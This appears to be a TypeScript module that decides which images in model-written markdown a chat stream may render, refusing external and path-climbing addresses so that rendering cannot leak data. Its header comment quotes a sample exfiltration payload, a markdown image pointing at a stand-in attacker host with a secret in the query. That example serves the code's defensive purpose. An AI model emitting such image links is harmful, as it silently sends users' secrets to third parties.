import { projectFileUrl } from '$lib/api';
import { attachmentKind, thumbnailable } from '$lib/attachmentFiles';

/**
 * Which images of a message the stream may draw (IMM-2932). An `<img>` fetches the moment it renders, so its address
 * must never make the browser contact a third party: `![x](https://evil.example/?q=secret)` would send the secret
 * to anyone watching the stream, with no click. Only three sources are drawn:
 *
 * - a file of the session's OWN project (a relative path, `huddle-file:<path>` or `/files/<this project id>/<path>`),
 *   read from this origin by the API, which confines it to the project and caps what it serves;
 * - a small `data:image/...;base64,` URI (the bytes are in the text; nothing is fetched);
 * - nothing else. An external address stays a link.
 */

/** The most a data: URI may be (the whole string): bigger is refused rather than drawn. */
export const MAX_DATA_URI = 512 * 1024;

/** The most images one message draws; the rest stay links so a long text cannot flood the page. */
export const MAX_IMAGES_PER_MESSAGE = 20;

export type ImageSource =
	/** A file of the session's project: `src` is what to draw, `full` the original for a tap. */
	| { kind: 'file'; src: string; full: string }
	| { kind: 'data'; src: string }
	/** Not drawn; shown as a link (an external web address, which the sanitiser keeps safe). */
	| { kind: 'link' }
	/** Not drawn and not linked: it names something this stream must not fetch or open. */
	| { kind: 'refused' };

const DATA_URI = /^data:image\/(?:png|jpeg|gif|webp|avif|svg\+xml);base64,[A-Za-z0-9+/]*={0,2}$/;
const SCHEME = /^[a-z][a-z0-9+.-]*:/i;
// Control characters (whitespace included), DEL and backslash: a browser reads `\` as `/`, so `\\host` is another host.
const UNSAFE = /[\u0000- \u007f\\]/;

/** A project path from the text of an image, or undefined when it climbs out, is absolute, or is not a path. */
function cleanPath(raw: string): string | undefined {
	if (raw.includes('?') || raw.includes('#')) return undefined;
	let decoded: string;
	try {
		decoded = decodeURIComponent(raw);
	} catch {
		return undefined;
	}
	if (/[\u0000-\u001f\u007f\\]/.test(decoded) || decoded.startsWith('/')) return undefined;
	const parts = decoded.split('/');
	const kept: string[] = [];
	for (const p of parts) {
		if (p === '..') return undefined;
		if (p === '.') continue;
		if (p === '') return undefined;
		kept.push(p);
	}
	return kept.length === 0 ? undefined : kept.join('/');
}

/** Decides what an image address in model text may become. `projectID` is the session's project; without one no file is drawn. */
export function resolveImageSource(href: string, projectID: string | undefined): ImageSource {
	if (/^data:/i.test(href)) {
		return href.length <= MAX_DATA_URI && DATA_URI.test(href) ? { kind: 'data', src: href } : { kind: 'refused' };
	}
	// Whitespace or a backslash anywhere is never a project path, and never worth a link.
	if (href === '' || UNSAFE.test(href)) return { kind: 'link' };
	let path: string | undefined;
	if (href.startsWith('//')) return { kind: 'link' };
	if (href.startsWith('/')) {
		const m = /^\/files\/([^/?#]+)\/(.+)$/.exec(href);
		if (!m) return { kind: 'refused' };
		let id: string;
		try {
			id = decodeURIComponent(m[1]);
		} catch {
			return { kind: 'refused' };
		}
		if (id !== projectID) return { kind: 'refused' };
		path = cleanPath(m[2]);
	} else if (SCHEME.test(href)) {
		if (!/^huddle-file:/i.test(href)) return { kind: 'link' };
		path = cleanPath(href.slice('huddle-file:'.length).replace(/^\/+/, ''));
	} else {
		path = cleanPath(href);
	}
	if (path === undefined) return { kind: 'refused' };
	if (!projectID) return { kind: 'link' };
	// Only the image types the files route answers inline: an SVG or any other file is not drawn from a project path.
	if (attachmentKind(path) !== 'image') return { kind: 'link' };
	const full = projectFileUrl(projectID, path, 'content');
	return { kind: 'file', src: thumbnailable(path) ? projectFileUrl(projectID, path, 'thumb') : full, full };
}

/** The longest external address the proxy takes (the API's own limit). */
const MAX_EXTERNAL_URL = 2048;

/**
 * An external image the stream may OFFER to load (IMM-2933): an absolute `https` address with a host and no
 * credentials. `host` is the full host (with any port) as the browser reads it, which is what the person is shown
 * before they tap: a name written with look-alike letters appears as its punycode form. Anything else stays a link.
 * Nothing is fetched here: the tap is the safeguard.
 */
export function externalImage(href: string): { url: string; host: string } | undefined {
	if (href.length > MAX_EXTERNAL_URL || UNSAFE.test(href) || !/^https:\/\/[^/?#]/i.test(href)) return undefined;
	let u: URL;
	try {
		u = new URL(href);
	} catch {
		return undefined;
	}
	if (u.hostname === '' || u.username !== '' || u.password !== '') return undefined;
	return { url: u.href, host: u.host };
}
